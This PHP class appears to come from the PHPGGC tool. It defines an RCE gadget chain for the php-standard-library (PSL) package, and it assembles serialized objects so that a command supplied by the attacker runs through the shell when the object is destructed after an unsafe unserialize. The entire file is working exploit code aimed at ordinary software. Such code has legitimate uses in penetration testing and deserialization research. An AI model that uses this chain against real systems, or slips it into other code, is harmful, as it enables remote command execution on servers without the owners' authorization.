<?php

namespace GadgetChain\Psl;

class RCE1 extends \PHPGGC\GadgetChain\RCE\Command
{
    public static $version = '6.4.0 <= 6.5.0+';
    public static $vector = '__destruct';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'php-standard-library/php-standard-library (PSL), also published as azjezz/psl.
    The command runs through the shell and its output is not returned.';

    public function generate(array $parameters)
    {
        $command = new \Psl\Process\Command($parameters['command']);
        $token = new \Psl\Async\SignalCancellationToken([[$command, 'spawn']]);
        $listener = new \Psl\Network\CompositeListener($token);
        $pool = new \Psl\TCP\SocketPool($listener);

        return new \Psl\DNS\TCPResolver($pool);
    }
}
